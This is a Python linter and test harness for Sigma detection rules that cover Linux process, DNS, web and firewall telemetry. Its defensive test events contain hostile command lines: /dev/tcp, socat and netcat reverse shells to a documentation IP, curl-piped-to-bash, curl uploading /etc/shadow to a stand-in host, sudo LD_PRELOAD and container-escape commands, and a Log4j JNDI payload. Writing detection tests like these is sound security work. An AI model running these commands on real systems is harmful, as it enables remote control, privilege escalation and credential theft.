#!/usr/bin/env python3
"""Multi-logsource Sigma linter, schema/baseline enforcer, and TP/FP balance tester."""

from __future__ import annotations

import ipaddress
import re
import sys
import uuid
from pathlib import Path
from typing import Any, Dict, List, Set

import yaml

ROOT = Path(__file__).resolve().parent.parent
RULES_DIR = ROOT / "rules"

REQUIRED_FIELDS = [
    "title",
    "id",
    "status",
    "description",
    "author",
    "date",
    "logsource",
    "detection",
    "falsepositives",
    "level",
]
VALID_STATUSES = {"experimental", "test", "stable", "deprecated", "unsupported"}
VALID_LEVELS = {"informational", "low", "medium", "high", "critical"}
FILENAME_RE = re.compile(r"^[a-z0-9_]+\.yml$")

# Strict per-category telemetry field allowlists (no ParentCommandLine, no uncollected fields)
ALLOWED_FIELDS_BY_CATEGORY = {
    "process_creation": {"ParentImage", "CurrentDirectory", "Image", "CommandLine", "User"},
    "dns": {"query"},
    "webserver": {"cs-uri", "c-ip"},
    "firewall": {"src_ip", "src_port", "dst_ip", "dst_port"},
}

EXPECTED_PREFIX_BY_CATEGORY = {
    "process_creation": "proc_creation_lnx_",
    "dns": "net_dns_",
    "webserver": "web_",
    "firewall": "net_firewall_",
}

# Fast non-regex matchers only (|re is strictly forbidden)
ALLOWED_MODIFIERS = {"", "contains", "contains|all", "startswith", "endswith", "cidr"}

CANONICAL_BASELINES = {
    "selection_child_shells": [
        "/sh", "/bash", "/dash", "/zsh", "/ksh", "/ash", "/rbash", "/busybox",
    ],
    "selection_child_shells_cmd": [
        "/sh", "/bash", "/dash", "/zsh", "/ksh", "/ash", "/rbash", "/busybox",
    ],
    "selection_child_net_tools": [
        "/curl", "/wget", "/fetch", "/lwp-download", "/tftp", "/ftp", "/nc", "/ncat", "/netcat", "/socat",
    ],
    "selection_child_recon_tools": [
        "/whoami", "/id", "/uname", "/hostname", "/ifconfig", "/ip", "/ss", "/netstat",
    ],
    "selection_child_interpreters": [
        "/python", "/python2", "/python3", "/perl", "/ruby", "/php", "/lua",
    ],
    "selection_child_interpreters_inline": [
        "/python", "/python2", "/python3", "/perl", "/ruby", "/php", "/lua",
    ],
}
CANONICAL_INLINE_FLAGS = [" -c ", " -e ", " -r "]

MUTUALLY_EXCLUSIVE_PARENT_RULES = {
    "proc_creation_lnx_rce_zero_tolerance_daemon_child.yml": ["selection_parent_zero_tolerance"],
    "proc_creation_lnx_rce_webserver_susp_child.yml": ["selection_parent_webserver"],
    "proc_creation_lnx_rce_app_jvm_runtime_child.yml": ["selection_parent_jvm", "selection_parent_worker"],
}


def eval_field(event_val: Any, modifier: str, pattern: Any) -> bool:
    if isinstance(pattern, list):
        if modifier == "contains|all":
            return all(str(p) in str(event_val) for p in pattern)
        return any(eval_field(event_val, modifier, p) for p in pattern)
    if modifier == "cidr":
        if not event_val:
            return False
        try:
            return ipaddress.ip_address(str(event_val)) in ipaddress.ip_network(str(pattern), strict=False)
        except ValueError:
            return False
    if modifier == "":
        return str(event_val) == str(pattern)
    sval = str(event_val)
    p = str(pattern)
    if modifier == "endswith":
        return sval.endswith(p)
    if modifier == "startswith":
        return sval.startswith(p)
    if modifier == "contains":
        return p in sval
    raise ValueError(f"Unsupported modifier: {modifier}")


def eval_selection(sel: Dict[str, Any], event: Dict[str, Any]) -> bool:
    for key, pat in sel.items():
        parts = key.split("|", 1)
        field = parts[0]
        mod = parts[1] if len(parts) > 1 else ""
        val = event.get(field, "")
        if not eval_field(val, mod, pat):
            return False
    return True


def lint_all_rules() -> Dict[str, Dict[str, Any]]:
    seen_ids: Dict[str, Path] = {}
    loaded: Dict[str, Dict[str, Any]] = {}
    errors: List[str] = []

    rule_files = sorted(RULES_DIR.rglob("*.yml"))
    if not rule_files:
        print("ERROR: No Sigma rules found under rules/", file=sys.stderr)
        sys.exit(1)

    for path in rule_files:
        fname = path.name
        if not FILENAME_RE.match(fname):
            errors.append(f"{path}: invalid filename characters")
        if not (10 <= len(fname) <= 70):
            errors.append(f"{path}: filename length {len(fname)} outside 10..70")

        with path.open("r", encoding="utf-8") as f:
            doc = yaml.safe_load(f)

        for req in REQUIRED_FIELDS:
            if req not in doc or not doc[req]:
                errors.append(f"{path}: missing required field '{req}'")

        cat = (doc.get("logsource") or {}).get("category", "")
        if cat not in ALLOWED_FIELDS_BY_CATEGORY:
            errors.append(f"{path}: unsupported logsource category '{cat}'")
            continue

        expected_prefix = EXPECTED_PREFIX_BY_CATEGORY[cat]
        if not fname.startswith(expected_prefix):
            errors.append(f"{path}: filename must start with '{expected_prefix}'")

        try:
            u = uuid.UUID(str(doc.get("id", "")))
            if u.version != 4:
                errors.append(f"{path}: UUID is not v4")
            if str(u) in seen_ids:
                errors.append(f"{path}: duplicate UUID with {seen_ids[str(u)]}")
            seen_ids[str(u)] = path
        except Exception:
            errors.append(f"{path}: invalid UUID '{doc.get('id')}'")

        if doc.get("status") not in VALID_STATUSES:
            errors.append(f"{path}: invalid status '{doc.get('status')}'")
        if doc.get("level") not in VALID_LEVELS:
            errors.append(f"{path}: invalid level '{doc.get('level')}'")

        det = doc.get("detection", {})
        if "condition" not in det:
            errors.append(f"{path}: missing detection.condition")

        allowed_fields = ALLOWED_FIELDS_BY_CATEGORY[cat]
        for k, v in det.items():
            if k == "condition" or not isinstance(v, dict):
                continue
            for fk in v.keys():
                parts = fk.split("|", 1)
                base_field = parts[0]
                modifier = parts[1] if len(parts) > 1 else ""
                if base_field not in allowed_fields:
                    errors.append(
                        f"{path}::{k}: disallowed field '{base_field}' for category '{cat}' "
                        f"(allowed: {sorted(allowed_fields)})"
                    )
                if modifier not in ALLOWED_MODIFIERS:
                    errors.append(
                        f"{path}::{k}: disallowed modifier '{modifier}' on '{fk}' "
                        f"(regex |re is forbidden; allowed: {sorted(ALLOWED_MODIFIERS)})"
                    )

        loaded[fname] = doc

    if errors:
        print("LINT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(f"[OK] Lint passed for {len(loaded)} Sigma rule(s) across all log sources (0 regexes, strict field allowlists)")
    return loaded


def verify_architecture_invariants(rules: Dict[str, Dict[str, Any]]) -> None:
    errors: List[str] = []
    for fname, doc in sorted(rules.items()):
        det = doc.get("detection", {})
        for sel_name, expected_list in CANONICAL_BASELINES.items():
            if sel_name in det:
                actual = det[sel_name].get("Image|endswith", [])
                if set(actual) != set(expected_list):
                    missing = sorted(set(expected_list) - set(actual))
                    extra = sorted(set(actual) - set(expected_list))
                    errors.append(f"{fname}::{sel_name} baseline drift (missing={missing}, extra={extra})")
                if sel_name == "selection_child_interpreters_inline":
                    flags = det[sel_name].get("CommandLine|contains", [])
                    if set(flags) != set(CANONICAL_INLINE_FLAGS):
                        errors.append(f"{fname}::{sel_name} inline flags drift: {flags}")

    parent_owners: Dict[str, str] = {}
    for fname, sel_names in MUTUALLY_EXCLUSIVE_PARENT_RULES.items():
        if fname not in rules:
            errors.append(f"Missing expected Layer-1 parent tier rule: {fname}")
            continue
        det = rules[fname]["detection"]
        for sn in sel_names:
            imgs: Set[str] = set(det.get(sn, {}).get("ParentImage|endswith", []))
            for img in sorted(imgs):
                if img in parent_owners:
                    errors.append(f"Parent overlap: '{img}' in both {parent_owners[img]} and {fname}")
                else:
                    parent_owners[img] = fname

    if errors:
        print("ARCHITECTURE INVARIANT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(
        f"[OK] Architecture invariants passed: canonical child baselines aligned & "
        f"{len(parent_owners)} Layer-1 parent daemons strictly disjoint"
    )


def run_fp_balance_tests(rules: Dict[str, Dict[str, Any]]) -> None:
    passed = 0

    def check(fname: str, label: str, event: Dict[str, Any], cond_fn, expected: bool) -> None:
        nonlocal passed
        det = rules[fname]["detection"]
        vals = {k: eval_selection(v, event) for k, v in det.items() if k != "condition"}
        got = bool(cond_fn(vals))
        if got != expected:
            print(f"  [FAIL] {fname} :: {label} (expected={expected}, got={got})", file=sys.stderr)
            sys.exit(1)
        passed += 1

    # --- Domain 1: App RCE & Generic Exec ---
    r1 = "proc_creation_lnx_rce_zero_tolerance_daemon_child.yml"
    r1_c = lambda v: v["selection_parent_zero_tolerance"] and (v["selection_child_shells"] or v["selection_child_net_tools"] or v["selection_child_recon_tools"] or v["selection_child_interpreters"]) and not (v["filter_main_pg_wal"] or v["filter_main_mysql_ha"] or v["filter_main_cups_legit"] or v["filter_main_mail_legit"])
    check(r1, "TP postgres->sh", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id"}, r1_c, True)
    check(r1, "FP postgres pgbackrest", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "pgbackrest archive-push pg_wal/01"}, r1_c, False)

    r2 = "proc_creation_lnx_rce_webserver_susp_child.yml"
    r2_c = lambda v: (v["selection_parent_webserver"] or v["selection_parent_phpfpm"]) and (v["selection_child_shells"] or (v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"])) or v["selection_child_recon_tools"] or v["selection_child_interpreters_inline"] or v["selection_child_sensitive_read"]) and not v["filter_main_php_mail"] and not v["filter_main_maintenance"]
    check(r2, "TP php-fpm8.2->sh", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id"}, r2_c, True)
    check(r2, "FP php-fpm->sendmail", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/sbin/sendmail -t -i"}, r2_c, False)
    check(r2, "FP nginx local curl", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl http://127.0.0.1:8080/health"}, r2_c, False)

    r3 = "proc_creation_lnx_rce_app_jvm_runtime_child.yml"
    r3_c = lambda v: (((v["selection_parent_jvm"] or v["selection_parent_worker"]) and ((v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"])) or v["selection_child_recon_tools"] or v["selection_child_interpreters_inline"])) or (v["selection_parent_jvm"] and (v["selection_jvm_server_cwd"] or v["selection_jvm_server_user"]) and v["selection_child_shells"] and not v["filter_main_jvm_ops"])) and not v["filter_main_ci_user"] and not v["filter_main_ci_cwd"]
    check(r3, "TP tomcat->bash", {"ParentImage": "/usr/bin/java", "CurrentDirectory": "/opt/tomcat/webapps", "User": "tomcat", "Image": "/bin/bash", "CommandLine": "/bin/bash -c id"}, r3_c, True)
    check(r3, "FP jenkins->sh", {"ParentImage": "/usr/bin/java", "CurrentDirectory": "/var/lib/jenkins/ws", "User": "jenkins", "Image": "/bin/sh", "CommandLine": "/bin/sh -c make"}, r3_c, False)

    r6 = "proc_creation_lnx_exec_remote_download_pipe_shell.yml"
    r6_c = lambda v: v["selection_fetch"] and v["selection_url"] and v["selection_pipe_shell"] and not v["filter_main_local_loopback"] and not v["filter_main_checksum_pipe"]
    check(r6, "TP curl|bash", {"Image": "/bin/sh", "CommandLine": "curl -s http://example.invalid/a.sh | bash"}, r6_c, True)
    check(r6, "FP curl|sha256sum", {"Image": "/bin/sh", "CommandLine": "curl -s https://example.com/a.tgz | sha256sum"}, r6_c, False)

    # --- Domain 2: Reverse Shell ---
    rs1 = "proc_creation_lnx_revshell_shell_builtin_dev_tcp.yml"
    rs1_c = lambda v: (v["selection_dev_net"] and v["selection_dev_net_redir"] and not v["filter_main_loopback_probe"]) or v["selection_zsh_tcp"] or (v["selection_nonlogin_user"] and v["selection_interactive_shell"] and not v["filter_main_su_admin"])
    check(rs1, "TP dev/tcp redir", {"Image": "/bin/bash", "CommandLine": "bash -i >& /dev/tcp/198.51.100.1/4444 0>&1"}, rs1_c, True)
    check(rs1, "FP loopback dev/tcp probe", {"Image": "/bin/bash", "CommandLine": "exec 3<>/dev/tcp/127.0.0.1/8080"}, rs1_c, False)

    rs2 = "proc_creation_lnx_revshell_pipe_netcat_socat_tls.yml"
    rs2_c = lambda v: (v["selection_fifo_cmd"] and v["selection_fifo_net"] and v["selection_fifo_shell"]) or v["selection_mkfifo_tmp_standalone"] or (v["selection_nc_img"] and v["selection_nc_exec"]) or (v["selection_socat_img"] and v["selection_socat_net"] and v["selection_socat_exec"]) or (v["selection_openssl_client"] and v["selection_pipe_shell"]) or (v["selection_telnet_relay"] and v["selection_pipe_shell"])
    check(rs2, "TP socat TCP+EXEC", {"Image": "/usr/bin/socat", "CommandLine": "socat TCP:198.51.100.1:4444 EXEC:/bin/sh,pty"}, rs2_c, True)
    check(rs2, "TP nc attached -e/bin/sh", {"Image": "/usr/bin/nc", "CommandLine": "nc 198.51.100.1 4444 -e/bin/sh"}, rs2_c, True)
    check(rs2, "TP standalone mkfifo /tmp/f", {"Image": "/usr/bin/mkfifo", "CommandLine": "mkfifo /tmp/f"}, rs2_c, True)
    check(rs2, "FP nc port check", {"Image": "/usr/bin/nc", "CommandLine": "nc -zv 10.0.0.5 443"}, rs2_c, False)

    # --- Domain 3: Privilege Escalation ---
    pe1 = "proc_creation_lnx_privesc_container_escape_ns_mount.yml"
    pe1_c = lambda v: ((v["selection_nsenter_pid1"] and v["selection_nsenter_ns_flags"]) or (v["selection_mount_host_dev"] and v["selection_mount_escape_target"]) or v["selection_chroot_host"] or v["selection_debugfs_disk"] or v["selection_cgroup_core_escape"] or v["selection_lxd_priv_escape"]) and not v["filter_main_systemd_maint"]
    check(pe1, "TP nsenter attached -t1 -muinp", {"ParentImage": "/bin/sh", "Image": "/usr/bin/nsenter", "CommandLine": "nsenter -t1 -muinp /bin/sh"}, pe1_c, True)
    check(pe1, "TP separate mount /dev/sda1 /mnt", {"ParentImage": "/bin/sh", "Image": "/usr/bin/mount", "CommandLine": "mount /dev/sda1 /mnt"}, pe1_c, True)
    check(pe1, "TP separate chroot /mnt /bin/sh", {"ParentImage": "/bin/sh", "Image": "/usr/sbin/chroot", "CommandLine": "chroot /mnt /bin/sh"}, pe1_c, True)
    check(pe1, "FP kubelet nsenter", {"ParentImage": "/usr/bin/kubelet", "Image": "/usr/bin/nsenter", "CommandLine": "nsenter -t 1 -m /bin/mount"}, pe1_c, False)

    pe3 = "proc_creation_lnx_privesc_sudo_polkit_mac_bypass.yml"
    pe3_c = lambda v: v["selection_sudo_cve_chroot"] or v["selection_sudo_cve_uid"] or (v["selection_env_hijack_wrapper"] and v["selection_env_hijack_key"] and v["selection_env_hijack_path"]) or (v["selection_pkexec_img"] and ((v["selection_service_parent"] and not v["filter_main_legit_sudo_root"]) or v["selection_pkexec_susp_cmd"])) or v["selection_aa_exec"] or v["selection_doas_service"]
    check(pe3, "TP sudo attached -R/tmp/woot", {"Image": "/usr/bin/sudo", "CommandLine": "sudo -R/tmp/woot id"}, pe3_c, True)
    check(pe3, "TP sudo LD_PRELOAD=/tmp/x.so", {"Image": "/usr/bin/sudo", "CommandLine": "sudo LD_PRELOAD=/tmp/x.so find"}, pe3_c, True)
    check(pe3, "FP normal sudo -u app", {"Image": "/usr/bin/sudo", "CommandLine": "sudo -u app /usr/bin/id"}, pe3_c, False)

    # --- Domain 4: Data Exfiltration ---
    ex1 = "proc_creation_lnx_exfil_database_dump_staging.yml"
    ex1_c = lambda v: (((v["selection_db_dump_img"] and v["selection_db_output_flag"]) or v["selection_redis_sqlite_dump"] or v["selection_shell_wrapper"]) and v["selection_susp_dest"]) and not v["filter_main_backup_cron"]
    check(ex1, "TP real execve mysqldump -r/var/www/db.sql", {"ParentImage": "/bin/bash", "User": "www-data", "Image": "/usr/bin/mysqldump", "CommandLine": "mysqldump -r/var/www/html/db.sql mydb"}, ex1_c, True)
    check(ex1, "TP real execve sh -c mysqldump > /var/www", {"ParentImage": "/usr/sbin/php-fpm", "User": "www-data", "Image": "/bin/sh", "CommandLine": "sh -c mysqldump --all-databases > /var/www/html/db.sql"}, ex1_c, True)
    check(ex1, "FP cron backup pg_dump -f /tmp", {"ParentImage": "/usr/sbin/cron", "User": "postgres", "Image": "/usr/bin/pg_dump", "CommandLine": "pg_dump -f /tmp/nightly.sql db"}, ex1_c, False)

    ex3 = "proc_creation_lnx_exfil_http_upload_and_p2p.yml"
    ex3_c = lambda v: ((v["selection_curl_upload"] or v["selection_wget_upload"]) and not v["filter_main_loopback"]) or v["selection_p2p_send"] or v["selection_public_drop"]
    check(ex3, "TP curl attached -T/etc/shadow", {"Image": "/usr/bin/curl", "CommandLine": "curl -T/etc/shadow http://example.invalid/up"}, ex3_c, True)
    check(ex3, "FP curl -d @file to localhost", {"Image": "/usr/bin/curl", "CommandLine": "curl -d @/tmp/req.json http://127.0.0.1:8080/api"}, ex3_c, False)

    ex4 = "proc_creation_lnx_exfil_cloud_sync_and_k8s_cp.yml"
    ex4_c = lambda v: ((v["selection_rclone_img"] or (v["selection_rclone_renamed_subcmd"] and v["selection_rclone_renamed_flags"])) or (v["selection_cloud_cli_img"] and v["selection_cloud_cli_upload"] and v["selection_cloud_cli_staged"]) or v["selection_kubectl_cp"]) and not v["filter_main_backup_cron"]
    check(ex4, "TP renamed rclone", {"Image": "/tmp/sysd", "CommandLine": "/tmp/sysd copy /data remote:bkt --config /tmp/r.conf --transfers 8"}, ex4_c, True)
    check(ex4, "FP cron backup rclone", {"ParentImage": "/usr/sbin/cron", "User": "backup", "Image": "/usr/bin/rclone", "CommandLine": "rclone sync /data remote:bkt"}, ex4_c, False)

    # --- Domain 5/6/7: Persistence, Evasion, Mining/Impact ---
    ev2 = "proc_creation_lnx_evasion_disable_security_controls.yml"
    ev2_c = lambda v: (v["selection_auditd_impair"] or v["selection_selinux_disable"] or v["selection_firewall_disable"] or (v["selection_agent_stop_cmd"] and v["selection_security_agents"])) and not v["filter_main_pkg_upgrade"]
    check(ev2, "TP stop falco", {"ParentImage": "/bin/bash", "Image": "/usr/bin/systemctl", "CommandLine": "systemctl stop falco"}, ev2_c, True)
    check(ev2, "FP dpkg upgrade stops falco", {"ParentImage": "/usr/bin/dpkg", "Image": "/usr/bin/systemctl", "CommandLine": "systemctl stop falco"}, ev2_c, False)

    im1 = "proc_creation_lnx_impact_cryptominer_cli_flags.yml"
    im1_c = lambda v: v["selection_stratum_proto"] or v["selection_miner_flags"] or v["selection_miner_pool_arg"] or v["selection_miner_img"]
    check(im1, "TP renamed xmrig flags", {"Image": "/tmp/kworker", "CommandLine": "/tmp/kworker -o stratum+tcp://pool.example.invalid:3333 --donate-level 1"}, im1_c, True)
    check(im1, "FP normal worker process", {"Image": "/usr/bin/python3", "CommandLine": "python3 worker.py --threads 4"}, im1_c, False)

    # --- Network: DNS, Web/URL, Firewall ---
    dns1 = "net_dns_oast_blind_rce_callback_domains.yml"
    dns1_c = lambda v: (v["selection_interactsh"] or v["selection_burp_dast_bxss"] or v["selection_domestic_dnslog"] or v["selection_apex_callbacks"]) and not v["filter_main_exact_polling"]
    check(dns1, "TP dnslog.cn callback", {"query": "abc123.dnslog.cn"}, dns1_c, True)
    check(dns1, "TP dig.pm real backend domain", {"query": "x1y2.ddns.1443.eu.org"}, dns1_c, True)
    check(dns1, "TP Invicti r87.me callback", {"query": "tok123.r87.me"}, dns1_c, True)
    check(dns1, "FP exact Burp polling host", {"query": "polling.oastify.com"}, dns1_c, False)
    check(dns1, "TP polling-prefix bypass attempt", {"query": "payload.polling.oastify.com"}, dns1_c, True)
    check(dns1, "FP normal domain", {"query": "api.github.com"}, dns1_c, False)

    dns_ssrf = "net_dns_ssrf_rebinding_and_webhook_inspectors.yml"
    dns_ssrf_c = lambda v: v["selection_dns_rebinding"] or v["selection_wildcard_ip_ssrf"] or v["selection_webhook_inspectors_sub"] or v["selection_webhook_inspectors_apex"]
    check(dns_ssrf, "TP rbndr.us DNS rebinding", {"query": "7f000001.a9fea9fe.rbndr.us"}, dns_ssrf_c, True)
    check(dns_ssrf, "TP traefik.me wildcard IP", {"query": "127-0-0-1.traefik.me"}, dns_ssrf_c, True)
    check(dns_ssrf, "TP webhook.site apex", {"query": "webhook.site"}, dns_ssrf_c, True)
    check(dns_ssrf, "FP normal domain", {"query": "registry.npmjs.org"}, dns_ssrf_c, False)

    dns_tun = "net_dns_public_tunnel_and_reverse_proxy.yml"
    dns_tun_c = lambda v: v["selection_ngrok_cloudflare_ms"] or v["selection_public_tunnels_intl"] or v["selection_domestic_frp_tunnels"] or v["selection_tunnel_apex"]
    check(dns_tun, "TP VSCode devtunnel", {"query": "abc.devtunnels.ms"}, dns_tun_c, True)
    check(dns_tun, "TP SakuraFRP natfrp.cloud", {"query": "cn-hk.natfrp.cloud"}, dns_tun_c, True)
    check(dns_tun, "FP normal microsoft domain", {"query": "update.code.visualstudio.com"}, dns_tun_c, False)

    web2 = "web_jndi_expression_and_rce_uri_probes.yml"
    web2_c = lambda v: v["selection_jndi_rce"] or v["selection_java_expr_rce"] or v["selection_php_cgi_rce"]
    check(web2, "TP obfuscated Log4j lookup in URI", {"cs-uri": "/search?q=${${lower:j}ndi:ldap://example.invalid/a}"}, web2_c, True)
    check(web2, "FP normal search query", {"cs-uri": "/search?q=java+tutorial"}, web2_c, False)

    web3 = "web_exposed_actuator_and_admin_endpoints.yml"
    web3_c = lambda v: v["selection_high_risk_uris"] and not v["filter_main_internal_client"]
    check(web3, "TP external actuator heapdump", {"cs-uri": "/actuator/heapdump", "c-ip": "198.51.100.25"}, web3_c, True)
    check(web3, "FP internal actuator check", {"cs-uri": "/actuator/heapdump", "c-ip": "10.0.1.5"}, web3_c, False)

    fw1 = "net_firewall_external_high_risk_mgmt_ports.yml"
    fw1_c = lambda v: v["selection_high_risk_ports"] and v["selection_internal_dst"] and not v["filter_main_internal_src"]
    check(fw1, "TP external to internal Redis 6379", {"src_ip": "198.51.100.9", "dst_ip": "10.0.2.10", "dst_port": 6379}, fw1_c, True)
    check(fw1, "FP internal to internal Redis 6379", {"src_ip": "10.0.1.5", "dst_ip": "10.0.2.10", "dst_port": 6379}, fw1_c, False)

    fw2 = "net_firewall_outbound_mining_revshell_imds.yml"
    fw2_c = lambda v: (v["selection_internal_src"] and v["selection_susp_outbound_ports"] and not v["filter_main_internal_dst"]) or v["selection_imds_dst"]
    check(fw2, "TP internal server to public port 4444", {"src_ip": "10.0.2.10", "dst_ip": "198.51.100.9", "dst_port": 4444}, fw2_c, True)
    check(fw2, "FP internal server to internal port 4444", {"src_ip": "10.0.2.10", "dst_ip": "10.0.2.20", "dst_port": 4444}, fw2_c, False)
    check(fw2, "TP IMDS IP access", {"src_ip": "10.0.2.10", "dst_ip": "169.254.169.254", "dst_port": 80}, fw2_c, True)

    print(f"[OK] All {passed} cross-domain TP/FP balance checks passed")


if __name__ == "__main__":
    loaded_rules = lint_all_rules()
    verify_architecture_invariants(loaded_rules)
    run_fp_balance_tests(loaded_rules)
